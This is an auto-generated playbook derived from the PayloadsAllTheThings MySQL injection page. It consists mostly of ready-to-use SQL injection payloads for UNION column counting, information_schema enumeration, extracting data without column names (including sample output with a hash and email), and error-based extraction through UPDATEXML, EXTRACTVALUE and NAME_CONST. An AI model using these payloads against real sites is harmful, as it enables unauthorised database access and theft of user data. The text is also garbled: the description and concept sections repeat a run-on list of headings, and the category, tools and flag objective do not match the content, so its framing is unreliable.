# MySQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7774B0D36A355FBE`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: SQL Injection/MySQL Injection.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/MySQL%20Injection.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

MYSQL Default Databases MYSQL Comments MYSQL Testing Injection MYSQL Union Based Detect Columns Number Iterative NULL Method ORDER BY Method LIMIT INTO Method Extract Database With Information_schema Extract Columns Name Without Information_Schema Extract Data Without Columns Name MYSQL Error Based MYSQL Error Based - Basic MYSQL Error Based - UpdateXML Function MYSQL Error Based - Extractvalue Function MYSQL Blind MYSQL Blind With Substring Equivalent MYSQL Blind Using A Conditional Statement MYSQL Blind With MAKE_SET MYSQL Blind With LIKE MySQL Blind With REGEXP MYSQL Time Based Using SLEEP in a Subselect Using Conditional Statements MYSQL DIOS - Dump in One Shot MYSQL Current Queries MYSQL Read Content of a File MYSQL Command Execution WEBSHELL - OUTFILE method WEBSHELL - DUMPFILE method COMMAND - UDF Library MYSQL INSERT MYSQL Truncation MYSQL Out of Band DNS Exfiltration UNC Path -

## Concept

MYSQL Default Databases MYSQL Comments MYSQL Testing Injection MYSQL Union Based Detect Columns Number Iterative NULL Method ORDER BY Method LIMIT INTO Method Extract Database With Information_schema Extract Columns Name Without Information_Schema Extract Data Without Columns Name MYSQL Error Based MYSQL Error Based - Basic MYSQL Error Based - UpdateXML Function MYSQL Error Based - Extractvalue Function MYSQL Blind MYSQL Blind With Substring Equivalent MYSQL Blind Using A Conditional Statement MYSQL Blind With MAKE_SET MYSQL Blind With LIKE MySQL Blind With REGEXP MYSQL Time Based Using SLEEP in a Subselect Using Conditional Statements MYSQL DIOS - Dump in One Shot MYSQL Current Queries MYSQL Read Content of a File MYSQL Command Execution WEBSHELL - OUTFILE method WEBSHELL - DUMPFILE method COMMAND - UDF Library MYSQL INSERT MYSQL Truncation MYSQL Out of Band DNS Exfiltration UNC Path -

## Objective

Reproduce the documented solution for MySQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Iterative NULL Method
- ORDER BY Method
- Extract Database With Information_Schema
- Extract Database With Information_Schema (command 2)

## Tools

strings, file

## Phases

### analysis: Iterative NULL Method

Systematically increase the number of columns in the UNION SELECT statement until the payload executes without errors or produces a visible change. Each iteration checks the compatibility of the column count.

Documented artifact:
UNION SELECT NULL;--
UNION SELECT NULL, NULL;-- 
UNION SELECT NULL, NULL, NULL;--

### analysis: ORDER BY Method

Keep incrementing the number until you get a False response. Even though GROUP BY and ORDER BY have different functionality in SQL, they both can be used in the exact same fashion to determine the number of columns in the query. Since the result is false for ORDER BY 4, it means the SQL query is only having 3 columns. In the UNION based SQL injection, you can SELECT arbitrary data to display on the page: -1' UNION SELECT 1,2,3--+. Similar to the previous method, we can check the number of column

Documented artifact:
ORDER BY 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,52,53,54,55,56,57,58,59,60,61,62,63,64,65,66,67,68,69,70,71,72,73,74,75,76,77,78,79,80,81,82,83,84,85,86,87,88,89,90,91,92,93,94,95,96,97,98,99,100--+ # Unknown column '4' in 'order clause'

**Expected:** the result is false for ORDER BY 4, it means the SQL query is only having 3 columns.

### exfiltration: Extract Database With Information_Schema

This query retrieves the names of all schemas (databases) on the server. This query retrieves the names of all tables within a specified schema (the schema name is represented by PLACEHOLDER). This query retrieves the names of all columns in a specified table. This query aims to retrieve data from a specific table.

Documented artifact:
UNION SELECT 1,2,3,4,...,GROUP_CONCAT(0x7c,schema_name,0x7c) FROM information_schema.schemata

### exfiltration: Extract Database With Information_Schema (command 2)

This query retrieves the names of all schemas (databases) on the server. This query retrieves the names of all tables within a specified schema (the schema name is represented by PLACEHOLDER). This query retrieves the names of all columns in a specified table. This query aims to retrieve data from a specific table.

Documented artifact:
UNION SELECT 1,2,3,4,...,GROUP_CONCAT(0x7c,table_name,0x7C) FROM information_schema.tables WHERE table_schema=PLACEHOLDER

### exfiltration: Extract Database With Information_Schema (command 3)

This query retrieves the names of all schemas (databases) on the server. This query retrieves the names of all tables within a specified schema (the schema name is represented by PLACEHOLDER). This query retrieves the names of all columns in a specified table. This query aims to retrieve data from a specific table.

Documented artifact:
UNION SELECT 1,2,3,4,...,GROUP_CONCAT(0x7c,column_name,0x7C) FROM information_schema.columns WHERE table_name=...

### exfiltration: Extract Data Without Columns Name

Extracting data from the 4th column without knowing its name. Injection example inside the query select author_id,title from posts where author_id=[INJECT_HERE]

Documented artifact:
SELECT `4` FROM (SELECT 1,2,3,4,5,6 UNION SELECT * FROM USERS)DBNAME;

### exfiltration: Extract Data Without Columns Name (command 2)

Extracting data from the 4th column without knowing its name. Injection example inside the query select author_id,title from posts where author_id=[INJECT_HERE]

Documented artifact:
MariaDB [dummydb]> SELECT AUTHOR_ID,TITLE FROM POSTS WHERE AUTHOR_ID=-1 UNION SELECT 1,(SELECT CONCAT(`3`,0X3A,`4`) FROM (SELECT 1,2,3,4,5,6 UNION SELECT * FROM USERS)A LIMIT 1,1);
+-----------+-----------------------------------------------------------------+
| author_id | title                                                           |
+-----------+-----------------------------------------------------------------+
|         1 | a45d4e080fc185dfa223aea3d0c371b6cc180a37:veronica80@example.org |
+-----------+-----------------------------------------------------------------+

### analysis: MYSQL Error Based - Basic

Works with MySQL >= 4.1

Documented artifact:
(SELECT 1 AND ROW(1,1)>(SELECT COUNT(*),CONCAT(CONCAT(@@VERSION),0X3A,FLOOR(RAND()*2))X FROM (SELECT 1 UNION SELECT 2)A GROUP BY X LIMIT 1))
'+(SELECT 1 AND ROW(1,1)>(SELECT COUNT(*),CONCAT(CONCAT(@@VERSION),0X3A,FLOOR(RAND()*2))X FROM (SELECT 1 UNION SELECT 2)A GROUP BY X LIMIT 1))+'

### analysis: MYSQL Error Based - UpdateXML Function

Shorter to read:

Documented artifact:
AND UPDATEXML(rand(),CONCAT(CHAR(126),version(),CHAR(126)),null)-
AND UPDATEXML(rand(),CONCAT(0x3a,(SELECT CONCAT(CHAR(126),schema_name,CHAR(126)) FROM information_schema.schemata LIMIT data_offset,1)),null)--
AND UPDATEXML(rand(),CONCAT(0x3a,(SELECT CONCAT(CHAR(126),TABLE_NAME,CHAR(126)) FROM information_schema.TABLES WHERE table_schema=data_column LIMIT data_offset,1)),null)--
AND UPDATEXML(rand(),CONCAT(0x3a,(SELECT CONCAT(CHAR(126),column_name,CHAR(126)) FROM information_schema.columns WHERE TABLE_NAME=data_table LIMIT data_offset,1)),null)--
AND UPDATEXML(rand(),CONCAT(0x3a,(SELECT CONCAT(CHAR(126),data_info,CHAR(126)) FROM data_table.data_column LIMIT data_offset,1)),null)--

### analysis: MYSQL Error Based - UpdateXML Function (command 2)

Shorter to read:

Documented artifact:
UPDATEXML(null,CONCAT(0x0a,version()),null)-- -
UPDATEXML(null,CONCAT(0x0a,(select table_name from information_schema.tables where table_schema=database() LIMIT 0,1)),null)-- -

### exfiltration: MYSQL Error Based - Extractvalue Function

Works with MySQL >= 5.1

Documented artifact:
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(CHAR(126),VERSION(),CHAR(126)))--
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(0X3A,(SELECT CONCAT(CHAR(126),schema_name,CHAR(126)) FROM information_schema.schemata LIMIT data_offset,1)))--
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(0X3A,(SELECT CONCAT(CHAR(126),table_name,CHAR(126)) FROM information_schema.TABLES WHERE table_schema=data_column LIMIT data_offset,1)))--
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(0X3A,(SELECT CONCAT(CHAR(126),column_name,CHAR(126)) FROM information_schema.columns WHERE TABLE_NAME=data_table LIMIT data_offset,1)))--
?id=1 AND EXTRACTVALUE(RAND(),CONCAT(0X3A,(SELECT CONCAT(CHAR(126),data_column,CHAR(126)) FROM data_schema.data_table LIMIT data_offset,1)))--

### analysis: MYSQL Error Based - NAME_CONST function (only for constants)

Works with MySQL >= 5.0

Documented artifact:
?id=1 AND (SELECT * FROM (SELECT NAME_CONST(version(),1),NAME_CONST(version(),1)) as x)--
?id=1 AND (SELECT * FROM (SELECT NAME_CONST(user(),1),NAME_CONST(user(),1)) as x)--
?id=1 AND (SELECT * FROM (SELECT NAME_CONST(database(),1),NAME_CONST(database(),1)) as x)--

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `SQL Injection/MySQL Injection.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/MySQL%20Injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
